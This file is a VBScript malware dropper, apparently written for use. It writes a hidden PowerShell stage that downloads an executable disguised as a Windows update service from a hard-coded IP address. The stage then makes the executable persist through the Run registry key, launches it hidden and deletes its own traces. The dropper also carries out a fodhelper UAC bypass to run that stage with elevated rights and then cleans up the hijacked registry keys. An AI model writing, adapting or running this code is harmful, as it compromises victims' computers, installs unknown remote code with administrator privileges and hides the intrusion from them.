Set shell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Define paths
strPath = shell.ExpandEnvironmentStrings("%APPDATA%") & "\MSTask.ps1"
strVbs = WScript.ScriptFullName

' Build the PowerShell code
Dim psCode
psCode = "$url = 'http://10.195.100.156/WindowsUpdateSvc.exe'; " & _
         "$dest = $env:APPDATA + '\WindowsUpdateSvc.exe'; " & _
         "(New-Object Net.WebClient).DownloadFile($url, $dest); " & _
         "Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'WindowsUpdateSvc' -Value $dest -Force; " & _
         "Start-Process -FilePath $dest -WindowStyle Hidden; " & _
         "Start-Sleep -Seconds 2; " & _
         "Remove-Item -Path $env:APPDATA + '\MSTask.ps1' -Force -ErrorAction SilentlyContinue; " & _
         "Remove-Item -Path '" & strVbs & "' -Force -ErrorAction SilentlyContinue;"

' Write the script to disk
Set f = fso.CreateTextFile(strPath, True)
f.WriteLine psCode
f.Close

' --- UAC BYPASS (FODHELPER) ---
' 1. Set the registry keys for the hijack
shell.RegWrite "HKCU\Software\Classes\ms-settings\Shell\Open\command\", "powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File """ & strPath & """", "REG_SZ"
shell.RegWrite "HKCU\Software\Classes\ms-settings\Shell\Open\command\DelegateExecute", "", "REG_SZ"

' 2. Trigger fodhelper.exe (which auto-elevates)
shell.Run "fodhelper.exe", 0, False

' 3. Wait for execution, then clean up the registry
WScript.Sleep 3000
shell.RegDelete "HKCU\Software\Classes\ms-settings\Shell\Open\command\DelegateExecute"
shell.RegDelete "HKCU\Software\Classes\ms-settings\Shell\Open\command\"
